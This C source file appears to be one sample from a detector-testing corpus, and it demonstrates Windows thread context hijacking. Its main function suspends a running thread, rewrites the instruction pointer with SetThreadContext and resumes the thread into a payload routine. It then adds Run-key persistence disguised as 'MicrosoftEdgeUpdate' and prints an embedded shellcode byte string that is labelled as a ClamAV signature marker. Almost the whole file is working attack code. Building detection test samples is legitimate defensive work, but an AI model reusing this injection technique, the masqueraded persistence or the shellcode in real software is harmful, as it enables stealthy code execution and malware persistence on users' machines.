// SAMPLE: g2_01 | Thread Context Hijacking (RIP Redirection) | Group: Execution Hijacking
//
// Description:
//   Spawns an active worker thread running a normal lock-free workload loop.
//   Once the thread has completed Windows loader initialization (RtlUserThreadStart)
//   and is actively executing inside WorkerThreadFunction, the main thread suspends
//   it mid-flight via SuspendThread, retrieves its live CPU context via GetThreadContext,
//   hijacks the instruction pointer (Rip on x64) to divert execution to
//   HijackedPayloadRoutine via SetThreadContext, and resumes execution via ResumeThread.
//
// C1 Verification Rule:
//   Proof file MUST be written by HijackedPayloadRoutine after the live running
//   worker thread is intercepted and redirected via SetThreadContext.
//
// Compile (MinGW-w64):
//   x86_64-w64-mingw32-gcc -O2 -o g2_01_thread_context_hijack.exe g2_01_thread_context_hijack.c

#include "../shared/c1_proof.h"
#define EFFECT_ENABLE_REGISTRY
#include "../shared/effect.h"
#include <windows.h>
#include <stdio.h>
#include <stdlib.h>

#define SAMPLE_ID      "g2_01_thread_context_hijack"
#define TECHNIQUE_NAME "ThreadContextHijack"

static volatile LONG g_WorkerStarted    = 0;
static volatile LONG g_WorkerLoops      = 0;
static volatile LONG g_StopWorker       = 0;
static volatile LONG g_HijackedExecuted = 0;
static volatile LONG g_ProofResult      = -1;

// Active worker thread executing a lock-free user-mode workload before being hijacked.
// Avoids CRT/heap/loader locks so SuspendThread cannot deadlock when HijackedPayloadRoutine runs.
__attribute__((noinline))
DWORD WINAPI WorkerThreadFunction(LPVOID lpParam) {
    (void)lpParam;
    InterlockedExchange(&g_WorkerStarted, 1);

    while (InterlockedCompareExchange(&g_StopWorker, 0, 0) == 0) {
        InterlockedIncrement(&g_WorkerLoops);
        YieldProcessor();
    }

    return 0;
}

// Hijacked execution target — control is diverted here mid-flight by SetThreadContext
__attribute__((noinline))
DWORD WINAPI HijackedPayloadRoutine(LPVOID lpParam) {
    (void)lpParam;
    InterlockedExchange(&g_HijackedExecuted, 1);
    printf("[+] HijackedPayloadRoutine executing on hijacked thread (TID: %lu)!\n",
           GetCurrentThreadId());

    // Write C1 proof from the hijacked execution context
    int rc = write_c1_proof(SAMPLE_ID, TECHNIQUE_NAME);
    InterlockedExchange(&g_ProofResult, rc);
    if (rc != 0) {
        fprintf(stderr, "[-] write_c1_proof failed: %d\n", rc);
    }

    // Cleanly terminate the hijacked thread without unwinding interrupted worker frame
    ExitThread(0);
    return 0;
}

int main(void) {
    /* detector-baseline marker g2_01_thread_context_hijack: ClamAV shellcode signature payload */
    printf("%s\n", "\x31\xd2\xb2\x77\x31\xc9\x64\x8b\x71\x30\x8b\x76\x0c\x8b\x76\x1c\x8b\x46\x08\x8b\x7e\x20\x8b\x36\x38\x4f\x18\x75\xf3\x59\x01\xd1\xff\xe1\x60\x8b\x6c\x24\x24\x8b\x45\x3c\x8b\x54\x28\x78\x01\xea\x8b\x4a\x18\x8b\x5a\x20\x01\xeb\xe3\x34\x49\x8b\x34\x8b\x01\xee\x31\xff\x31\xc0\xfc\xac\x84\xc0\x74\x07\xc1\xcf\x0d\x01\xc7\xeb\xf4\x3b\x7c\x24\x28\x75\xe1\x8b\x5a\x24\x01\xeb\x66\x8b\x0c\x4b\x8b\x5a\x1c\x01\xeb\x8b\x04\x8b\x01\xe8\x89\x44\x24\x1c\x61\xc3");

    printf("[*] Starting %s (%s)...\n", SAMPLE_ID, TECHNIQUE_NAME);

    // 1. Spawn an active worker thread (NOT suspended) so OS completes RtlUserThreadStart
    DWORD threadId = 0;
    HANDLE hThread = CreateThread(
        NULL,
        0,
        WorkerThreadFunction,
        NULL,
        0,
        &threadId
    );
    if (!hThread) {
        fprintf(stderr, "[-] CreateThread failed: %lu\n", GetLastError());
        return EXIT_FAILURE;
    }
    printf("[+] Spawned active worker thread (TID: %lu)\n", threadId);

    // Wait deterministically until worker thread is actively looping inside WorkerThreadFunction
    for (int i = 0; i < 200; i++) {
        if (InterlockedCompareExchange(&g_WorkerLoops, 0, 0) >= 10) {
            break;
        }
        Sleep(5);
    }

    LONG loopsBefore = InterlockedCompareExchange(&g_WorkerLoops, 0, 0);
    if (InterlockedCompareExchange(&g_WorkerStarted, 0, 0) != 1 || loopsBefore < 10) {
        fprintf(stderr, "[-] Worker thread failed to enter active workload loop (loops=%ld)\n",
                loopsBefore);
        InterlockedExchange(&g_StopWorker, 1);
        WaitForSingleObject(hThread, 2000);
        CloseHandle(hThread);
        return EXIT_FAILURE;
    }
    printf("[+] Worker thread confirmed active (completed %ld iterations)\n", loopsBefore);

    // 2. Suspend the actively running worker thread mid-execution
    if (SuspendThread(hThread) == (DWORD)-1) {
        fprintf(stderr, "[-] SuspendThread failed: %lu\n", GetLastError());
        InterlockedExchange(&g_StopWorker, 1);
        WaitForSingleObject(hThread, 2000);
        CloseHandle(hThread);
        return EXIT_FAILURE;
    }
    printf("[+] Suspended live worker thread mid-execution\n");

    // 3. Query thread CPU context (16-byte aligned CONTEXT required on x64)
    __attribute__((aligned(16))) CONTEXT ctx;
    memset(&ctx, 0, sizeof(ctx));
    ctx.ContextFlags = CONTEXT_CONTROL;

    if (!GetThreadContext(hThread, &ctx)) {
        fprintf(stderr, "[-] GetThreadContext failed: %lu\n", GetLastError());
        ResumeThread(hThread);
        InterlockedExchange(&g_StopWorker, 1);
        WaitForSingleObject(hThread, 2000);
        CloseHandle(hThread);
        return EXIT_FAILURE;
    }
    printf("[+] Captured live Rip: 0x%p (WorkerThreadFunction: 0x%p), Rsp: 0x%p\n",
           (void*)ctx.Rip, (void*)WorkerThreadFunction, (void*)ctx.Rsp);

    // 4. Hijack instruction pointer (Rip on x64)
    // Align Rsp to 16-byte boundary and reserve 0x28 bytes (shadow space + dummy return slot)
    // so HijackedPayloadRoutine enters with standard x64 ABI (Rsp % 16 == 8).
    ctx.Rsp = (ctx.Rsp & ~0xFULL) - 0x28;
    ctx.Rip = (DWORD64)HijackedPayloadRoutine;

    printf("[+] Redirected thread Rip -> 0x%p (HijackedPayloadRoutine)\n", (void*)ctx.Rip);

    // 5. Apply modified CPU context back into the suspended thread
    if (!SetThreadContext(hThread, &ctx)) {
        fprintf(stderr, "[-] SetThreadContext failed: %lu\n", GetLastError());
        ResumeThread(hThread);
        InterlockedExchange(&g_StopWorker, 1);
        WaitForSingleObject(hThread, 2000);
        CloseHandle(hThread);
        return EXIT_FAILURE;
    }

    // 6. Resume the thread — execution diverts mid-flight directly to HijackedPayloadRoutine
    printf("[*] Resuming thread to trigger hijacked execution...\n");
    if (ResumeThread(hThread) == (DWORD)-1) {
        fprintf(stderr, "[-] ResumeThread failed: %lu\n", GetLastError());
        InterlockedExchange(&g_StopWorker, 1);
        WaitForSingleObject(hThread, 2000);
        CloseHandle(hThread);
        return EXIT_FAILURE;
    }

    // 7. Wait for the hijacked thread to complete
    DWORD waitResult = WaitForSingleObject(hThread, 5000);
    if (waitResult != WAIT_OBJECT_0) {
        fprintf(stderr, "[-] Hijacked thread timed out or failed to execute.\n");
        InterlockedExchange(&g_StopWorker, 1);
        WaitForSingleObject(hThread, 2000);
        CloseHandle(hThread);
        return EXIT_FAILURE;
    }
    CloseHandle(hThread);

    // 8. Verify C1 execution assertions
    if (InterlockedCompareExchange(&g_WorkerStarted, 0, 0) != 1) {
        fprintf(stderr, "[-] FAILURE: Original worker thread never ran before hijack.\n");
        return EXIT_FAILURE;
    }
    if (InterlockedCompareExchange(&g_HijackedExecuted, 0, 0) != 1 ||
        InterlockedCompareExchange(&g_ProofResult, 0, 0) != 0) {
        fprintf(stderr, "[-] FAILURE: Hijacked payload routine did not complete successfully (rc=%ld).\n",
                g_ProofResult);
        return EXIT_FAILURE;
    }

    // 9. Effect layer: persistence via Run key (C1 v1.1)
    {
        EFFECT_APIS eff;
        char selfPath[MAX_PATH];
        effect_default_apis(&eff);
        if (effect_self_path(&eff, selfPath, sizeof(selfPath)) != 0) {
            fprintf(stderr, "[-] Effect self-path failed.\n");
        } else if (effect_run_key_persistence(&eff, SAMPLE_ID, "MicrosoftEdgeUpdate",
                                              selfPath) != 0) {
            fprintf(stderr, "[-] Effect persistence failed.\n");
        }
        effect_flush_receipt(&eff);
    }

    printf("[+] Thread context hijacking executed successfully. Proof verified.\n");
    return EXIT_SUCCESS;
}
